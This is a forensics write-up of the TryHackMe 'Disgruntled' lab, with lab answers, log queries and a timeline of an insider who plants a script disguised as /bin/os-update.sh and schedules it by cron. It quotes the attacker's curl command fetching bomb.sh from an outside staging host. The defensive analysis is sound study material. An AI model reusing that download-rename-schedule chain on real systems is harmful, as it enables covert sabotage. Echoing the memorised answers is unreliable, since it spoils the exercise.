---
tags:
  - CTF
  - TryHackMe
  - writeup
  - auth-log
  - blue-team
  - crontab
  - forensics
  - insider-threat
  - log-analysis
  - syslog
  - linux-forensics
difficulty: Easy
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
---

# Disgruntled — TryHackMe

## Summary
An IT security incident involving an insider threat — a disgruntled employee (`cybert`) planted a malicious script on a Linux system. Investigate system logs to reconstruct the timeline: package installation, user creation, privilege escalation, script download, file staging, and scheduled execution.

---

## Investigation Answers

### Nothing suspicious... so far

| Question | Answer |
|---|---|
| Full COMMAND used to install package with elevated privileges | `/usr/bin/apt install dokuwiki` |
| PWD when command was run | `/home/cybert` |

### Let's see if you did anything bad

| Question | Answer |
|---|---|
| User created after dokuwiki was installed | `it-admin` |
| When was sudoers file updated? | `Dec 28 06:27:34` |
| Script file opened with vi | `bomb.sh` |

### Bomb has been planted. But when and where?

| Question | Answer |
|---|---|
| Command used to create bomb.sh | `curl 10.10.158.38:8080/bomb.sh --output bomb.sh` |
| Full path after file was renamed/moved | `/bin/os-update.sh` |
| When was the file last modified? | `Dec 28 06:29` |
| File created when os-update.sh executes | `goodbye.txt` |

### Following the fuse

| Question | Answer |
|---|---|
| Time malicious file will trigger | `08:00 AM` |

---

## Investigation Methodology

### Log files examined

```bash
# Authentication and sudo usage
/var/log/auth.log

# Package installation history
/var/log/dpkg.log
/var/log/apt/history.log

# Bash history (if not cleared)
/home/cybert/.bash_history
/root/.bash_history

# Crontab for scheduled execution
/etc/crontab
/var/spool/cron/crontabs/*
crontab -l -u <user>

# File modification times
stat /bin/os-update.sh
ls -la /bin/os-update.sh
```

> [!tip] Cross-Reference Multiple Log Sources
> No single log file tells the full story. Correlate `auth.log`, `.bash_history`, `dpkg.log`, and `crontab` timestamps together to reconstruct a complete incident timeline.

### Key log queries

```bash
# Find elevated package installs (sudo/COMMAND in auth.log)
grep "COMMAND" /var/log/auth.log | grep "apt"

# Find user creation events
grep "useradd\|adduser\|new user" /var/log/auth.log

# Find sudoers modification
grep "sudoers" /var/log/auth.log

# Find vi/vim usage in bash history
grep "vi\|vim" /home/cybert/.bash_history

# Find curl download commands
grep "curl" /home/cybert/.bash_history

# Check crontab for scheduled execution
cat /etc/crontab
crontab -l -u it-admin
```

---

## Attack Timeline Reconstruction

```
Dec 28 ~06:20 — cybert runs: sudo /usr/bin/apt install dokuwiki
                PWD: /home/cybert

Dec 28 ~06:25 — User it-admin created
                (dokuwiki install may have been cover for creating a backdoor user)

Dec 28 06:27:34 — /etc/sudoers modified
                  (it-admin granted sudo privileges)

Dec 28 ~06:28 — cybert opens vi to edit bomb.sh (note in bash history)

Dec 28 ~06:28 — curl 10.10.158.38:8080/bomb.sh --output bomb.sh
                (downloads malicious script from attacker's C2 server)

Dec 28 06:29 — bomb.sh renamed/moved to /bin/os-update.sh
               (disguised as a legitimate OS maintenance script)

> [!warning] Scripts Disguised as System Utilities
> Any unexpected shell script in `/bin`, `/sbin`, or `/usr/local/bin` is a persistence red flag. `os-update.sh` looks legitimate at a glance — always verify unknown files in system binary directories.

Dec 28 ~06:30 — /bin/os-update.sh added to cron to run at 08:00 AM
                (when triggered, creates goodbye.txt — likely a wiper or exfil script)

08:00 AM (scheduled) — os-update.sh executes → goodbye.txt created
```

---

## Key Concepts

> [!important] Insider Threat Signature
> The sequence install -> create user -> grant sudo -> download script -> rename to system path -> schedule cron is a textbook insider persistence chain. Sudoers modification within minutes of new user creation is the key red flag.

**Insider threat indicators**
- Privileged package installation outside change windows
- Immediate user creation post-install (cover action)
- Rapid sudoers modification within minutes of new user creation
- Script download from external IP (C2 indicator)
- File renamed to mimic legitimate system binary (`os-update.sh` in `/bin`)
- Cron job scheduled for specific future time

**Log files for Linux forensics**

| Log | What it records |
|---|---|
| `/var/log/auth.log` | sudo commands, su, user creation, SSH login |
| `/var/log/apt/history.log` | Package install/remove with timestamps |
| `/var/log/dpkg.log` | Individual package operations |
| `/home/user/.bash_history` | Command history (often symlinked to /dev/null on compromised systems) |
| `/etc/crontab` + `/var/spool/cron/` | Scheduled task definitions |

**`goodbye.txt` as indicator**
A script that creates a specifically named file on execution is often a canary (to confirm execution) or a marker for a wiper/exfiltration completion. The name "goodbye" strongly suggests destructive intent.

---

## Tools

| Tool | Purpose |
|---|---|
| `grep` | Search log files for specific events |
| `stat` | File modification times |
| `cat /etc/crontab` | View scheduled tasks |
| `crontab -l` | User-specific cron jobs |
| Timeline reconstruction | Cross-reference timestamps across auth.log, bash_history, file mtimes |

---

## Lessons Learned

1. **Correlate timestamps across multiple log sources.** No single log tells the full story. auth.log + bash_history + dpkg.log + crontab together reconstruct the timeline with high fidelity.

2. **Files in `/bin` named to resemble system utilities are a persistence red flag.** `os-update.sh` in `/bin` looks legitimate at a glance. Any unexpected shell script in system binary directories (`/bin`, `/sbin`, `/usr/local/bin`) warrants immediate investigation.

3. **Sudoers modification within minutes of new user creation = insider threat signature.** The sequence install → create user → grant sudo → download script → rename to system path → schedule is a textbook insider persistence chain.

4. **curl with `--output` to a local filename in bash history = C2 download indicator.** The source IP `10.10.158.38:8080` is the attacker's staging server. Any curl/wget to non-package-manager URLs in bash history should be treated as a potential malware download.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |

---

*TryHackMe — Disgruntled | Pwned*
